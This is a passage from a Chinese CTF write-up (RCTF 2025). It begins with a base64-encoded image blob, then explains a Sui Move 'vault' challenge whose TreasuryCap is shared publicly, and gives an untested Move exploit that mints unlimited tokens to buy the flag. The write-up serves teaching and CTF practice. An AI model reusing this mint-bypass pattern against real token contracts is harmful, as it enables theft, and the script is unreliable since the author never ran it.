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","timestamp":1763185601520}
```

用脚本数据过滤，还原图片最后得到：

*[图片缺失: flag_c4.jpg]*

虽然图片有点问题，但是不影响看出是无影工具。

# vault

```bash
某初创公司新写了一个Vault，但是上线的第一天就被黑客入侵，但是公司内的工程师看了很久都不知道漏洞在哪，请你来帮忙找找
A certain startup has developed a new Vault, but it was hacked on the very first day it went online. The engineers in the company have been looking into it for a long time but still can’t figure out where the vulnerability is. Please help them find it.

Online Environment

1.95.2.49 26000-26002
```

题目环境已经关闭，但是不影响找漏洞。我是直接丢给AI了，我知道这道题是想考对于小语言的快速理解能力，但是AI的辅助会更快。

经过分析，**漏洞位于 vault_coin 模块的权限控制上，而复杂的 vault 数学逻辑很大程度上是误导（Red Herring）。**

### 漏洞核心：权限泄露 (Exposed Privileged Object)

漏洞出现在 challenge::vault_coin 模块的 init 函数中：

```rust
fun init(otw: VAULT_COIN, ctx: &mut TxContext) {
        // ... 创建 coin metadata ...

        let initial_coin = coin::mint(&mut treasury_cap, INITIAL_SUPPLY, ctx);
        transfer::public_transfer(initial_coin, sender);

        // 漏洞就在这一行！
        transfer::public_share_object(treasury_cap);
    }
```

#### 为什么这是漏洞？

1. **TreasuryCap 是铸币权的象征**：在 Sui Move 中，拥有 TreasuryCap 的人可以随意铸造（mint）和销毁（burn）代币 T。
2. **Shared Object 的特性**：代码使用了 transfer::public_share_object(treasury_cap)。这意味着 TreasuryCap 变成了一个**共享对象**。
3. **任何人都可以使用共享对象**：在 Sui 的可编程交易块（PTB）中，任何人都可以将共享对象作为参数传入任何公开（public）函数中。
4. **sui::coin::mint 是公开的**：Sui 标准库中的 coin::mint 函数是 public 的，只要你有 &mut TreasuryCap，你就可以调用它。

**结论**：虽然题目设计了 request_airdrop 来限制每个人只能领 50亿 代币，但由于 TreasuryCap 是共享的，你可以完全绕过这个限制，直接调用 sui::coin::mint 给自己铸造无限的代币。

---

### 所谓的 “Vault” 逻辑（误导项）

题目中的 Vault 模块使用了类似 DeFi 中 ERC4626 的份额计算逻辑，但它有一个恶意的初始化设置：

```rust
let vault = Vault {
            id: object::new(ctx),
            total_balance: balance::zero<VAULT_COIN>(),
            total_shares: 1_000_000_000_000, // 1万亿的幻影份额
        };
```

如果你试图通过 deposit 存钱来赚取收益，你会发现因为这 1,000,000,000,000 初始空头份额的存在，你的资金会被极大稀释（Dilution）。这是一个经典的 “Inflation Attack” 防御机制的极端版本，但在 CTF 中，它通常意味着“不要试图通过正常交互赚这里的钱，这是个黑洞”。

### 攻击利用步骤 (Exploit Path)

要拿到 Flag，你需要满足 buy_flag 的两个条件：

1. proof_amount >= 100_000_000_000 (1000亿)。
2. vec_set::contains(&tracker.recipients, &sender) (你必须在空投名单里)。

**攻击脚本逻辑（伪代码/PTB思路）：**

你需要在一个交易块（Transaction Block）中完成以下操作，或者分步执行：

1. **调用 challenge::vault::request_airdrop**：
   – 目的：将你的地址加入 tracker.recipients，满足条件2。
   – 结果：你会得到 5,000,000,000 代币。
2. **调用 sui::coin::mint**：
   – 利用漏洞：获取共享的 TreasuryCap 对象。
   – 参数：TreasuryCap 对象, 数量 100_000_000_000 (或更多), ctx。
   – 结果：你凭空铸造了 1000亿 代币给这一单交易。
3. **调用 challenge::vault::buy_flag**：
   – 将你铸造的 Coin（或者 Airdrop+铸造的合并 Coin）传入。
   – 满足所有检查，获得 Flag 对象。

move攻击脚本：

```rust
// 引入题目模块
use challenge::vault::{Self, Vault, AirdropTracker};
use challenge::vault_coin::VAULT_COIN;

public entry fun pwn(
    tracker: &mut AirdropTracker,
    vault: &mut Vault,
    treasury_cap: &mut TreasuryCap<VAULT_COIN>, // 直接传入共享的 TreasuryCap
    ctx: &mut TxContext
) {
    let sender = tx_context::sender(ctx);

    // 1. 先领空投，为了让自己的名字进入 tracker 名单
    // 注意：request_airdrop 内部也会 mint 币给 sender
    vault::request_airdrop(tracker, treasury_cap, ctx);

    // 2. 利用泄露的 TreasuryCap 权限，直接给自己铸造足够的币
    // 目标是 100_000_000_000，这里我们多铸一点确保足够
    let minted_coin = coin::mint(treasury_cap, 100_000_000_000, ctx);

    // 3. 购买 Flag
    // 此时我们不仅满足了名单要求，手里的钱也足够了
    vault::buy_flag(tracker, vault, minted_coin, ctx);
}
```

由于没有在线环境，也不知道脚本是否正确，而且真的要深入理解吗，AI工具分析得到漏洞不行吗？

**高手懒得写**：由于这道题的漏洞（Shared Object 权限泄露）在 Sui Move 开发中属于“入门级低级错误”，高手一眼就能看出来，不需要解释，直接丢脚本完事。

**为了解题而解题**：很多人其实也是从别的地方抄的，或者是试出来的，他们可能也讲不清楚原理。

[RCTF 2025 WriteUp](https://grrchmy.cn/2025/12/05/rctf-2025-writeup/)
<https://grrchmy.cn/2025/12/05/rctf-2025-writeup/>

作者
:   清屿

发布于
:   2025年12月5日

更新于
:   2025年12月5日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#RCTF](https://grrchmy.cn/tag/rctf/)
